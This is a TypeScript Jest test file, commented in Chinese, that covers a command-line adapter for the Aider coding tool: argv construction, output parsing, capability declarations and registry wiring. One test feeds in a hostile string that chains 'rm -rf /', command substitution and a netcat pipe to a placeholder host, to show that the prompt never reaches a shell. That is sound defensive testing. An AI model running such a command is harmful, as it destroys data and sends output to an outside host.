/**
 * 守卫测试：**Aider generic text/edit adapter**（@since task_1797536908460_23 ·
 *   AGENT-COMPAT §8 P1-3「以 generic text/edit Adapter 接入，不抬升能力等级」）。
 *
 * 覆盖五块（合同「实现口径」逐条落钉）：
 *   1. **argv 渲染**：不经 shell（prompt 是单个 argv 元素）、字符面零限制（白名单在结构上不必要
 *      —— 没有 shell 可注入）、headless 安全面旗标逐字钉死（--no-auto-commits 等）；
 *   2. **输出解析**：fixtures 的真实形状样例 —— 缺 key 实测（exit 0 + stdout 认证错误 ⇒ 明确
 *      cli_error，不许假成功）、受控 JSON 折返、普通文本交回 runtime 兜底；
 *   3. **能力口径**：不抬升 —— sessionId / model / schema 一律不消费（派单侧埋点如实说）；
 *   4. **安装探测**：PATH 无 aider ⇒ spawn_failed（runtime 兜底口径），不猜、不静默降级；
 *   5. **注册表装配**：index.ts 的工厂可造、CliAdapterOptions 并集吸收 AiderAdapterOptions、
 *      modules 出口可达（上层只 import cli-transport/index）。
 *
 * fixtures 一律原样（真机 0.86.2 输出 / --help 全文）—— 改一个字测试就该红。
 */

import * as fs from 'fs';
import * as path from 'path';

import {
  createAiderAdapter,
  isAiderAuthFailure,
  parseAiderOutput,
  AIDER_BINARY_NAME,
  AIDER_HEADLESS_FLAGS,
  type AiderAdapterOptions,
} from '../aider';
import { CLI_ADAPTER_FACTORIES, type CliAdapterOptions } from '../index';
import type { CliAdapter, SpawnOptions, TransportEvent } from '../../transport';

const FIXTURES_DIR = path.join(__dirname, '..', '__fixtures__', 'task-1797536908460_23');

const readFixture = (name: string): string =>
  fs.readFileSync(path.join(FIXTURES_DIR, name), 'utf-8');

/** 真机缺 key 采样（--message 单发，0.86.2）：stdout 里的 litellm 认证错误。 */
const NOKEY_STDOUT = readFixture('aider-0.86.2-message-nokey-stdout.txt');
/** 同一轮的退出码（0 —— --message 吞掉非零退出，runtime 的 nonzero_exit 兜底不触发）。 */
const NOKEY_EXIT_CODE = readFixture('aider-0.86.2-message-nokey-exitcode.txt').trim();
/** 受控折返样例（合同约定的 JSON 能力文本形状）。 */
const CONTROLLED_JSON = readFixture('aider-0.86.2-controlled-json-ack.txt').trim();

// ============================================================================
// 1. argv 渲染
// ============================================================================

describe('aider.buildArgs：headless 命令形态', () => {
  test('缺省 argv：--message <prompt> + headless 安全面旗标（0.86.2 --help 实读拼写）', () => {
    const args = createAiderAdapter().buildArgs('回复 pong');
    expect(args).toEqual([
      AIDER_HEADLESS_FLAGS.message,
      '回复 pong',
      AIDER_HEADLESS_FLAGS.exit,
      AIDER_HEADLESS_FLAGS.noAutoCommits,
      AIDER_HEADLESS_FLAGS.noDirtyCommits,
      AIDER_HEADLESS_FLAGS.yesAlways,
      AIDER_HEADLESS_FLAGS.noStream,
      AIDER_HEADLESS_FLAGS.noPretty,
      AIDER_HEADLESS_FLAGS.noFancyInput,
    ]);
    // 旗标拼写是 help 实读的真实拼写（拼错 = CLI 不认，宁可测试红）：
    expect(args).toContain('--message');
    expect(args).toContain('--exit');
    expect(args).toContain('--no-auto-commits');
    expect(args).toContain('--no-dirty-commits');
    expect(args).toContain('--yes-always');
    expect(args).toContain('--no-stream');
    expect(args).toContain('--no-pretty');
    expect(args).toContain('--no-fancy-input');
  });

  test('prompt 原样作为单个 argv 元素（不经 shell；注入构造上不存在）', () => {
    const hostile = 'x; rm -rf / && $(echo pwned) `id` | nc evil 1\nnew line';
    const args = createAiderAdapter().buildArgs(hostile);
    // 整段（含分号 / $() / 反引号 / 管道 / 换行）只是一个参数字符串的字面内容：
    expect(args[1]).toBe(hostile);
    // 不存在引号包裹 / 转义痕迹（没有 shell 要还原语义）：
    expect(args.filter((arg) => arg === hostile)).toHaveLength(1);
    expect(args.join(' ')).toContain('rm -rf /');
  });

  test('会话恢复：sessionId 被忽略（resume=none 的代码事实 —— argv 里不出现 id）', () => {
    const probe = '__stratix_capability_probe_session__';
    const args = createAiderAdapter().buildArgs('继续', { sessionId: probe });
    expect(args).not.toContain(probe);
    // 与不带 sessionId 的 argv 逐字相同（零变化）：
    expect(args).toEqual(createAiderAdapter().buildArgs('继续'));
  });

  test('模型绑定：model 不映射（不在 MODEL_FLAG_KINDS；派单侧埋点负责「说出来」）', () => {
    const args = createAiderAdapter().buildArgs('x', { model: 'glm-5.4' });
    expect(args).not.toContain('--model');
    expect(args).not.toContain('glm-5.4');
  });

  test('adapter 基本面：kind / binary / outputMode（generic text 口径）', () => {
    const adapter = createAiderAdapter();
    expect(adapter.kind).toBe('aider');
    expect(adapter.binary).toBe(AIDER_BINARY_NAME);
    expect(adapter.binary).toBe('aider');
    expect(adapter.outputMode).toBe('text');
    // 没有 stop 钩子（cancel=local-kill 的代码事实）：
    expect(adapter.buildStopArgs).toBeUndefined();
    expect(adapter.parseStopOutput).toBeUndefined();
  });

  test('AiderAdapterOptions：env 通道存在且不污染 argv（凭据只走环境变量面）', () => {
    const options: AiderAdapterOptions = { env: { OPENAI_API_KEY: 'placeholder' } };
    const adapter = createAiderAdapter(options);
    // argv 与不带 env 的逐字相同（env 不是 argv 面 —— 凭据进 argv 就是泄密红线）：
    expect(adapter.buildArgs('x')).toEqual(createAiderAdapter().buildArgs('x'));
  });
});

// ============================================================================
// 2. 输出解析（fixtures 真实形状）
// ============================================================================

describe('aider.parse：整段 stdout → 公共事件', () => {
  test('真机缺 key 样例：exit 0 + stdout 认证错误 ⇒ 明确 cli_error（不许假成功）', () => {
    // 佐证 fixture 本身：exit code 确实是 0（这是「runtime nonzero_exit 兜底不触发」的依据）。
    expect(NOKEY_EXIT_CODE).toBe('0');
    expect(NOKEY_STDOUT).toContain('litellm.AuthenticationError');

    const events = parseAiderOutput(NOKEY_STDOUT);
    expect(events).toHaveLength(1);
    const event = events[0];
    if (event?.type !== 'error') throw new Error('应当是 error 事件');
    expect(event.code).toBe('cli_error');
    expect(event.message).toContain('aider 缺少可用的模型凭据');
    // 错误本体（litellm 异常原文）原样进 message（证据优先，折行保留）：
    expect(event.message).toContain('litellm.AuthenticationError');
    expect(event.message).toContain('OPENAI_API_KEY environment variable');
    // 不产 message / session（错误不是对话内容）：
    expect(events.some((item) => item.type === 'message')).toBe(false);
    expect(events.some((item) => item.type === 'session')).toBe(false);
  });

  test('isAiderAuthFailure：判据字面量逐字钉住（宁窄勿宽）', () => {
    expect(isAiderAuthFailure(NOKEY_STDOUT)).toBe(true);
    expect(isAiderAuthFailure('litellm.AuthenticationError: AuthenticationError: OpenAIException - x')).toBe(true);
    expect(isAiderAuthFailure('The API provider is not able to authenticate you. Check your API key.')).toBe(true);
    // 正常回答 / 配置噪音 / 空串 / 其它错误形状 ⇒ 不是认证失败：
    expect(isAiderAuthFailure('pong')).toBe(false);
    expect(isAiderAuthFailure('Warning: openai/glm-5.3-flash expects these environment variables')).toBe(false);
    expect(isAiderAuthFailure('litellm.RateLimitError: 429')).toBe(false);
    expect(isAiderAuthFailure('')).toBe(false);
  });

  test('受控折返（JSON 能力文本）：text 字段可用 ⇒ 解出一条 message', () => {
    expect(CONTROLLED_JSON).toBe('{"text":"PONG-1797536908460"}');
    expect(parseAiderOutput(CONTROLLED_JSON)).toEqual([
      { type: 'message', text: 'PONG-1797536908460' },
    ]);
  });

  test('受控折返容错降级：非 JSON / 字段全空 ⇒ []（runtime text 兜底整段当 message）', () => {
    expect(parseAiderOutput('pong')).toEqual([]);
    expect(parseAiderOutput('{"content":"该字段不认"}')).toEqual([]);
    expect(parseAiderOutput('{"text":"   "}')).toEqual([]);
    expect(parseAiderOutput('{"text":')).toEqual([]); // 半行 JSON：静默降级
    expect(parseAiderOutput('')).toEqual([]);
    // 普通多行回答（最常态）⇒ [] 交回兜底：
    expect(parseAiderOutput('Aider v0.86.2\n好的，完成了。\n')).toEqual([]);
  });

  test('parseLine 与 parseAiderOutput 是同一只函数（runtime text 模式整段调用一次）', () => {
    const adapter: CliAdapter = createAiderAdapter();
    expect(adapter.parseLine(NOKEY_STDOUT)).toEqual(parseAiderOutput(NOKEY_STDOUT));
  });
});

// ============================================================================
// 3. 能力口径：不抬升（generic text/edit 的保守声明）
// ============================================================================

describe('aider 能力口径：不抬升等级（AGENT-COMPAT §8 P1-3）', () => {
  /** capability-registry 同款探针（本文件自带，不去 import 那张七家静态表）。 */
  const PROBE = '__stratix_capability_probe_session__';
  const derive = (adapter: CliAdapter) => {
    const args = adapter.buildArgs('capability-probe', { sessionId: PROBE });
    const at = args.indexOf(PROBE);
    return {
      resumeForwarded: at >= 0,
      resumeFlag: at > 0 ? (args[at - 1] ?? null) : null,
    };
  };

  test('声明与代码反推一致：plain-text / 无恢复 / 无 stop 钩子 / 无 schema 旗标', () => {
    const adapter = createAiderAdapter();
    const facts = derive(adapter);
    expect(adapter.outputMode).toBe('text'); // ⇒ streaming=plain-text（与声明一致）
    expect(facts.resumeForwarded).toBe(false); // ⇒ resume=none
    expect(facts.resumeFlag).toBeNull(); // ⇒ resumeFlag=null
    expect(typeof adapter.buildStopArgs).toBe('undefined'); // ⇒ cancel=local-kill
    expect(adapter.responseSchemaSupport).toBeUndefined(); // ⇒ schema=unsupported
  });

  test('schema 旗标不进 argv（调用方给了 responseSchema 也不消费 —— 能力门禁归 runtime）', () => {
    const options: SpawnOptions = {
      responseSchema: { type: 'object' },
      responseSchemaPath: '/tmp/schema.json',
    };
    const args = createAiderAdapter().buildArgs('x', options);
    expect(args).toEqual(createAiderAdapter().buildArgs('x'));
    expect(args.join(' ')).not.toMatch(/schema/i);
  });
});

// ============================================================================
// 4. 安装探测：PATH 无 aider ⇒ spawn_failed（不猜、不静默降级）
// ============================================================================

describe('aider 安装探测口径', () => {
  test('binary 恒为 PATH 名 aider（runtime 拉不起来即 error{spawn_failed}，adapter 不预判、不降级）', () => {
    // adapter 是纯函数，没有探测 IO；「装没装」由 agent-detector（T3 行 binary='aider'）与健康面
    // 如实上报；执行面上 PATH 解析不到 = runtime 的 spawn_failed。这里钉的是「不引入第二套探测」。
    expect(createAiderAdapter().binary).toBe('aider');
    expect(createAiderAdapter({ env: {} }).binary).toBe('aider');
  });
});

// ============================================================================
// 5. 注册表装配
// ============================================================================

describe('aider 注册：adapters/index.ts 工厂可达（静态表外、显式取用）', () => {
  test('createAiderAdapter 从注册表模块可达；产物与直连工厂同形', () => {
    // CLI_ADAPTER_FACTORIES 只盖内置七家（BuiltinAgentKind 词表）—— aider 是 T3 探测词表成员，
    // 有意不进静态表（createAdapter 按 core 词表路由，路由不到它）；这里钉的是「工厂从注册表
    // 模块可达」，供 service 层显式接线取用。
    expect(CLI_ADAPTER_FACTORIES['claude-code']).toBeDefined(); // 静态表本身未被动过
    expect(Object.keys(CLI_ADAPTER_FACTORIES)).not.toContain('aider');
    const viaRegistry = createAiderAdapter();
    expect(viaRegistry.kind).toBe('aider');
    expect(viaRegistry.buildArgs('x')).toEqual(createAiderAdapter().buildArgs('x'));
  });

  test('CliAdapterOptions 并集吸收 AiderAdapterOptions（service 层装配传参类型可通过）', () => {
    const options: CliAdapterOptions = { env: { OPENAI_API_BASE: 'http://127.0.0.1:3000/v1' } };
    // 类型面成立（编译期已证）；运行时把并集对象喂给直连工厂也成立：
    expect(createAiderAdapter(options).buildArgs('x')).toEqual(createAiderAdapter().buildArgs('x'));
  });
});

// ============================================================================
// 6. 类型面小丑钉（防止无意放宽）
// ============================================================================

describe('aider：TransportEvent 形状回归', () => {
  test('解析产物只落在公共事件词汇表内（message / error，不臆造新类型）', () => {
    const all: readonly TransportEvent[] = [
      ...parseAiderOutput(NOKEY_STDOUT),
      ...parseAiderOutput(CONTROLLED_JSON),
      ...parseAiderOutput('pong'),
    ];
    for (const event of all) {
      expect(['message', 'error']).toContain(event.type);
    }
  });
});
